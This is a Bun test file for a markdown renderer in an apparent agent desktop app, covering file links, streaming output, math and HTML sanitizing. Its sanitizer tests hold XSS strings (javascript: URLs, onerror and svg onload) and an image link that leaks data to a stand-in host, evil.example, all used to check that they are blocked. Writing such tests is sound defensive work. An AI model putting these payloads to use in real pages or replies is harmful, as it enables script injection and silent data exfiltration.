// 流式 markdown：每一步，渲染好的前面几块加上最后的 tail，都和整段一次渲染的一样
import { expect, test } from "bun:test";
import { codePath, keepAttr, loadMath, mendInline, newStreamed, parseFileLink, renderMarkdown, renderMarkdownFile, streamMarkdown } from "../src/markdown.ts";
import { parentOf, runTime } from "../src/format.ts";

test("链接的目标是不是本地文件、第几行（同 dsh 的 parseFileLink）", () => {
  expect(parseFileLink("src/app.ts")).toEqual({ path: "src/app.ts" });
  expect(parseFileLink("/abs/app.ts#L42")).toEqual({ path: "/abs/app.ts", line: 42 });
  expect(parseFileLink("/abs/app.ts#L42-L50")).toEqual({ path: "/abs/app.ts", line: 42 });
  expect(parseFileLink("src/app.ts:42")).toEqual({ path: "src/app.ts", line: 42 });
  expect(parseFileLink("src/app.ts:42:7")).toEqual({ path: "src/app.ts", line: 42 });
  expect(parseFileLink("src/app.ts:42-50")).toEqual({ path: "src/app.ts", line: 42 });
  expect(parseFileLink("C:%5Cwork%5Capp.ts#L3")).toEqual({ path: "C:\\work\\app.ts", line: 3 });
  expect(parseFileLink("my%20file.md")).toEqual({ path: "my file.md" });
  expect(parseFileLink("https://example.com/a.ts")).toBeUndefined();
  expect(parseFileLink("mailto:a@b.c")).toBeUndefined();
  expect(parseFileLink("#install")).toBeUndefined();
  expect(parseFileLink("a.ts?x=1")).toBeUndefined();
});

test("行内代码像文件路径的才当成文件：要有扩展名，没有 / 时扩展名要是常见的", () => {
  expect(codePath("src/app.ts:42")).toEqual({ path: "src/app.ts", line: 42 });
  expect(codePath("apps/desktop/src/app.ts")).toEqual({ path: "apps/desktop/src/app.ts" });
  expect(codePath("README.md")).toEqual({ path: "README.md" });
  expect(codePath("index.ts#L7")).toEqual({ path: "index.ts", line: 7 });
  expect(codePath("C:\\work\\a.rs:3")).toEqual({ path: "C:\\work\\a.rs", line: 3 });
  for (const no of ["props.app", "JSON.parse", "s.busy", "@uncarved/jade-api", "jade/desktop", "npm install", "v1.2.3", "a.ts()", "example.com/a.js", "foo"]) expect([no, codePath(no)]).toEqual([no, undefined]);
});

test("对话里：本地文件的链接和像路径的行内代码是文件链接，代码块里、网址链接里的不是；预览 .md 文件时不做", () => {
  const html = renderMarkdown("看 [app.ts:42](</abs/app.ts#L42>) 和 `src/b.ts:7`，[文档](https://x.dev) [`c.ts`](https://x.dev)\n\n```\nsrc/c.ts:1\n```");
  expect(html).toContain('<a class="file-link" href="#" data-path="/abs/app.ts" data-line="42"');
  expect(html).toContain('data-path="src/b.ts" data-line="7"');
  expect(html).toContain('<a href="https://x.dev" target="_blank" rel="noreferrer"><code>c.ts</code></a>');
  expect(html).not.toContain('data-path="src/c.ts"');
  expect(html).not.toContain('data-path="c.ts"');
  expect(renderMarkdownFile("[a](docs/a.md) `src/b.ts`")).not.toContain("file-link");
});

test("代码块上面一条有语言、换行开关（默认换行）和复制", () => {
  const html = renderMarkdown("```ts\nconst a = 1\n```");
  expect(html).toContain('<span class="code-lang">ts</span>');
  expect(html).toContain('class="code-wrap on"');
  expect(html).toContain('aria-pressed="true"');
  expect(html).toContain('class="code-copy"');
});

test("一轮用了多久：12s、1m 3s、1h 0m 5s，不到 1 s 算 1 s", () => {
  expect(runTime(400)).toBe("1s");
  expect(runTime(12_900)).toBe("12s");
  expect(runTime(63_000)).toBe("1m 3s");
  expect(runTime(3_605_000)).toBe("1h 0m 5s");
});

test("对话里的 markdown 不认 HTML，预览 .md 文件时认（之后过 sanitize）", () => {
  const readme = '<p align="center">一个 Agent：<b>一切功能都是插件</b>。</p>';
  expect(renderMarkdown(readme)).toContain("&lt;p align=");
  expect(renderMarkdownFile(readme)).toContain('<p align="center">');
  expect(renderMarkdownFile(readme)).toContain("<b>一切功能都是插件</b>");
});

test("sanitize 留下的属性：白名单里的；href、src 只要安全的网址", () => {
  expect(keepAttr("align", "center")).toBe(true);
  expect(keepAttr("width", "36")).toBe(true);
  expect(keepAttr("mathvariant", "normal")).toBe(true);
  expect(keepAttr("onerror", "alert(1)")).toBe(false);
  expect(keepAttr("style", "position:fixed")).toBe(false);
  expect(keepAttr("id", "x")).toBe(false);
  expect(keepAttr("href", "https://example.com")).toBe(true);
  expect(keepAttr("href", "docs/a.md")).toBe(true);
  expect(keepAttr("href", "#install")).toBe(true);
  expect(keepAttr("href", " JavaScript:alert(1)")).toBe(false);
  expect(keepAttr("src", "https://cdn.jsdelivr.net/npm/@uncarved/jade/assets/logo.svg")).toBe(true);
  expect(keepAttr("src", "./logo.png")).toBe(true);
  expect(keepAttr("src", "data:image/png;base64,AAAA")).toBe(true);
  expect(keepAttr("src", "data:image/svg+xml,<svg onload=x>")).toBe(false);
  expect(keepAttr("src", "file:///C:/secret.png")).toBe(false);
  // 省了协议的网上地址（会绕过 remoteImage 直接加载）、网址里夹制表符、换行的
  expect(keepAttr("src", "//evil.example/x.png")).toBe(false);
  expect(keepAttr("src", " \\\\evil.example/x.png")).toBe(false);
  expect(keepAttr("src", "/\t/evil.example/x.png")).toBe(false);
  expect(keepAttr("href", "//evil.example/")).toBe(false);
  expect(keepAttr("href", "java\tscript:alert(1)")).toBe(false);
  expect(keepAttr("href", "\u0001javascript:alert(1)")).toBe(false);
  expect(keepAttr("src", "\u0001//evil.example/x.png")).toBe(false);
  expect(keepAttr("src", "/logo.png")).toBe(true);
});

const SAMPLE = [
  "# Title",
  "",
  "Some *text* with `code` and a link https://example.com.",
  "continued lazily",
  "",
  "Setext heading",
  "---",
  "",
  "- a",
  "- b",
  "",
  "  still b",
  "",
  "1. one",
  "",
  "2. two",
  "",
  "> quote",
  "lazy quote",
  "",
  "```ts",
  "const x = 1;",
  "",
  "const y = 2;",
  "```",
  "",
  "| a | b |",
  "|---|---|",
  "| 1 | 2 |",
  "",
  "    indented code",
  "",
  "***",
  "",
  "中文段落，最后一行没有换行",
].join("\n");

/** 一块一块地喂，每次检查拼起来的和整段渲染的一样 */
function feed(text: string, size: number) {
  const st = newStreamed();
  let frozen = "";
  for (let n = size; ; n += size) {
    const now = text.slice(0, Math.min(n, text.length));
    const r = streamMarkdown(st, now);
    if (r.reset) frozen = "";
    frozen += r.append;
    expect(frozen + r.tail).toBe(renderMarkdown(now));
    if (n >= text.length) return;
  }
}

test("fed one character at a time, and in larger chunks, matches rendering the whole text", () => {
  for (const size of [1, 3, 7, 40]) feed(SAMPLE, size);
});

test("marks that are not finished yet do not show while streaming", () => {
  for (const [src, want] of [
    ["这是 **加", "这是 **加**"],
    ["这是 **加粗*", "这是 **加粗**"],
    ["这是 **加粗**", "这是 **加粗**"],
    ["这是 **", "这是 "],
    ["这是 *", "这是 "],
    ["运行 `npm ru", "运行 `npm ru`"],
    ["运行 `", "运行 "],
    ["**运行 `npm ru", "**运行 `npm ru`**"],
    ["看 [app.ts](src/ap", "看 app.ts"],
    ["2 * 3 和 a_b", "2 * 3 和 a_b"],
    ["`a ** b` 之后", "`a ** b` 之后"],
    ["\\*\\*不是", "\\*\\*不是"],
  ] as const) expect(mendInline(src)).toBe(want);
});

test("while streaming the text only grows, and a starting list never flashes as a heading", () => {
  const text = "先看 **两个地方**：\n- 第一处 `a.ts` 的 **加粗**\n- 第二处\n\n1. 一\n2. 二\n\n结尾 `code` 文字。";
  const st = newStreamed();
  let frozen = "";
  let had = "";
  for (let n = 1; n <= text.length; n++) {
    const r = streamMarkdown(st, text.slice(0, n), true);
    if (r.reset) frozen = "";
    frozen += r.append;
    const html = frozen + r.tail;
    expect(html).not.toMatch(/<h[1-6]|\*/);
    const plain = html.replace(/<[^>]*>/g, "").replace(/\s/g, "");
    expect(plain.startsWith(had)).toBe(true);
    had = plain;
  }
  expect(frozen + streamMarkdown(st, text, true).tail).toBe(renderMarkdown(text));
});

test("CRLF line ends", () => {
  feed(SAMPLE.replaceAll("\n", "\r\n"), 5);
});

test("text that is not a continuation starts over", () => {
  const st = newStreamed();
  streamMarkdown(st, "para one\n\npara two\n\npara three");
  const r = streamMarkdown(st, "other");
  expect(r.reset).toBe(true);
  expect(r.append + r.tail).toBe(renderMarkdown("other"));
});

test("earlier blocks are rendered once: each step only parses the last two blocks", () => {
  const st = newStreamed();
  const paras = Array.from({ length: 200 }, (_, i) => `paragraph ${i} ${"word ".repeat(40)}`).join("\n\n");
  let parsed = 0;
  for (let n = 100; n < paras.length; n += 100) {
    const before = st.frozen;
    streamMarkdown(st, paras.slice(0, n));
    parsed += n - before;
  }
  // 每次重新解析的只有最后两块左右，不是全文
  expect(parsed / Math.ceil(paras.length / 100)).toBeLessThan(1000);
});

test("bold ending in punctuation right before CJK text is still bold", () => {
  for (const [src, inner] of [
    ["**列表项（一）**说明文字", "列表项（一）"],
    ["这是**加粗：**后面的文字", "加粗："],
    ["注意**“引号”**的情况", "“引号”"],
    ["使用 **`foo()`**函数", "<code>foo()</code>"],
  ] as const) expect(renderMarkdown(src)).toContain(`<strong>${inner}</strong>`);
});

test("公式：$…$、$$…$$、\\(…\\)、\\[…\\] 变成 MathML，公式里的 ` 不当行内代码", async () => {
  await loadMath();
  const html = renderMarkdown("$$y \\sim_zy` -\\iff p_E^\\star(a|z,y`)$$");
  expect(html).toContain('<math display="block"');
  expect(html).not.toContain("<code>");
  expect(html).not.toContain("$$");
  expect(renderMarkdown("设 $x^2$ 和 \\(y\\)")).toMatch(/<p>设 <math>.*<\/math> 和 <math>.*<\/math><\/p>/);
  expect(renderMarkdown("段落\n\\[\n\\frac{a}{b}\n\\]\n")).toContain('<div class="math-block"><math display="block"');
  const block = renderMarkdown("$$\na + b\n= c\n$$\n");
  expect(block).toContain('<div class="math-block">');
  expect(block).toContain("<mi>a</mi>");
  // 代码里的 $ 不动
  expect(renderMarkdown("`$x$`")).toContain("<code>$x$</code>");
});

test("不是公式的 $：钱数、转义的、没收尾的", async () => {
  await loadMath();
  for (const src of ["花了 $5 和 $10", "价格 $ 20 $", "写 \\$x\\$", "没写完的 $$a + b", "$x $"]) expect(renderMarkdown(src)).not.toContain("<math");
  expect(renderMarkdown("$$a$$ 和 $$b$$")).toContain("<p><math");
});

test("写错的公式原样显示，指上去看错在哪", async () => {
  await loadMath();
  const html = renderMarkdown("$\\notacommand{x}$");
  expect(html).toContain('<code class="math-error" title="');
  expect(html).toContain("$\\notacommand{x}$</code>");
});

test("流式输出带公式的文字，拼起来和整段渲染的一样", async () => {
  await loadMath();
  const text = ["开头 $a$ 和 $$b$$。", "", "$$", "\\sum_{i=1}^n i", "= \\frac{n(n+1)}{2}", "$$", "", "\\[ x \\]", "", "结尾 \\(y` z\\)"].join("\n");
  for (const size of [1, 4, 13]) feed(text, size);
});

test("公式：Temml 第一次用到时才加载，加载完重新渲染和流式输出会重画", async () => {
  // 新导入一份模块，避免前面的公式测试已经加载过 Temml
  const fresh = (await import(`../src/markdown.ts?math=${Date.now()}`)) as typeof import("../src/markdown.ts");
  const pending = fresh.renderMarkdown("$x^2$");
  expect(pending).toContain('class="math-pending"');
  expect(pending).not.toContain("<math");
  const st = fresh.newStreamed();
  const first = fresh.streamMarkdown(st, "开头 $x^2$");
  expect(first.append + first.tail).toContain("math-pending");

  await fresh.loadMath();
  expect(fresh.renderMarkdown("$x^2$")).toContain("<math");
  const second = fresh.streamMarkdown(st, "开头 $x^2$");
  expect(second.reset).toBe(true);
  expect(second.append + second.tail).toContain("<math");
});

test("对话里的远程图片改成外链，不静默外发请求；文件预览保留 img", () => {
  const reply = renderMarkdown("![exfil](https://evil.example/leak?x=1)");
  expect(reply).not.toContain("<img");
  expect(reply).toContain('href="https://evil.example/leak?x=1"');
  for (const src of ["//evil.example/leak", "https:evil.example/leak", "HTTP://evil.example/x", "ftp://evil.example/x"]) {
    expect(renderMarkdown(`![x](${src})`)).not.toContain("<img");
  }
  expect(renderMarkdown("![x](data:image/png;base64,AAAA)")).toContain("<img");
  expect(renderMarkdownFile("![pic](https://example.com/a.png)")).toContain('<img src="https://example.com/a.png"');
});

test("没写完的长代码块一截一截地接：字一个不差，前面的不再给出来；写完了和整段渲染的一样", () => {
  const line = 'const s = `a <b> ${1}`; // x & y\n';
  const plain = (html: string) => html.replace(/<[^>]*>/g, "").replaceAll("&lt;", "<").replaceAll("&gt;", ">").replaceAll("&amp;", "&").replaceAll("&quot;", '"').replaceAll("&#39;", "'").replaceAll("&#x27;", "'");
  for (const [open, close, nl] of [["```ts", "```", "\n"], ["~~~~", "~~~~~", "\r\n"], ["```ts", "```", "\r\n"]] as const) {
    const code = `${line.repeat(120)}\n  \`\`\`x 不是收尾\n${line.repeat(80)}`;
    const text = `前面一段\n\n第二段\n\n${open}\n${code}${close}\n\n后面 **一段**`.replaceAll("\n", nl);
    const st = newStreamed();
    let frozen = "";
    let tail = "";
    let body = "";
    let largest = 0;
    let steps = 0;
    for (let n = 37; ; n += 37) {
      const now = text.slice(0, n);
      const r = streamMarkdown(st, now);
      expect(r.reset && frozen !== "").toBe(false);
      if (r.code && !r.tail) {
        steps++;
        largest = Math.max(largest, r.code.append.length + r.code.tail.length);
      } else {
        frozen += r.append;
        tail = r.tail;
        body = "";
      }
      if (r.code) {
        body += r.code.append;
        // 页面上的样子：接在最后一个代码块的 code 里
        const whole = frozen + tail.replace(/<\/code><\/pre>\s*<\/div>\s*$/, "") + body + r.code.tail;
        expect(plain(whole).trimEnd()).toBe(plain(renderMarkdown(now)).trimEnd());
      } else expect(frozen + tail).toBe(renderMarkdown(now));
      if (n >= text.length) break;
    }
    expect(steps).toBeGreaterThan(100);
    // 每次只有一截，不是整块（这里整块高亮后有几万个字符）
    expect(largest).toBeLessThan(12_000);
  }
});

test("the parent folder keeps the path's own separator", () => {
  expect(parentOf("/Users/alice/app")).toBe("/Users/alice");
  expect(parentOf("/Users/alice/app/")).toBe("/Users/alice");
  expect(parentOf("/app")).toBe("/");
  expect(parentOf("/")).toBe("/");
  expect(parentOf("C:\\code\\app")).toBe("C:\\code");
  expect(parentOf("C:\\app")).toBe("C:\\");
  expect(parentOf("C:\\")).toBe("C:\\");
});

test("Windows 路径里的反斜杠不是转义：正文、链接和图片的目标都原样留着", () => {
  const links = renderMarkdown("[f](C:\\Users\\me\\.jade\\_x\\a.ts#L3) ![图](C:\\Users\\me\\.a\\b.png) [空格](<C:\\my dir\\.a\\b.ts>)");
  expect(links).toContain('data-path="C:\\Users\\me\\.jade\\_x\\a.ts" data-line="3"');
  // 本机的图片显示不了，变成文件链接
  expect(links).toContain('data-path="C:\\Users\\me\\.a\\b.png"');
  expect(links).toContain('data-path="C:\\my dir\\.a\\b.ts"');
  expect(renderMarkdown("看 C:\\Users\\me\\.jade\\_x_\\(1)\\a.ts 这里")).toContain("看 C:\\Users\\me\\.jade\\_x_\\(1)\\a.ts 这里");
  // 模型自己转义过的
  expect(renderMarkdown("C:\\\\Users\\\\.jade")).toContain("C:\\Users\\.jade");
  expect(renderMarkdown("[f](C:\\\\Users\\\\.jade\\\\a.ts)")).toContain('data-path="C:\\Users\\.jade\\a.ts"');
  // 别处的转义不变
  expect(renderMarkdown("1\\. \\*不是斜体\\* 注意:\\_x\\_")).toBe("<p>1. *不是斜体* 注意:_x_</p>\n");
});

test("长代码块收尾的同一帧末尾有刚起头的记号：先不露出来，下一帧不用从头重画", () => {
  const code = `\`\`\`ts\n${"const a = 1;\n".repeat(300)}`;
  const st = newStreamed();
  streamMarkdown(st, `前面\n\n${code}`, true);
  expect(st.open).toBeDefined();
  const r = streamMarkdown(st, `前面\n\n${code}\`\`\`\n\n1`, true);
  expect(r.tail).not.toContain("<p>1</p>");
  expect(streamMarkdown(st, `前面\n\n${code}\`\`\`\n\n1.`, true).reset).toBe(false);
  expect(streamMarkdown(st, `前面\n\n${code}\`\`\`\n\n1. 一`, true).tail).toContain("<li>一</li>");
});
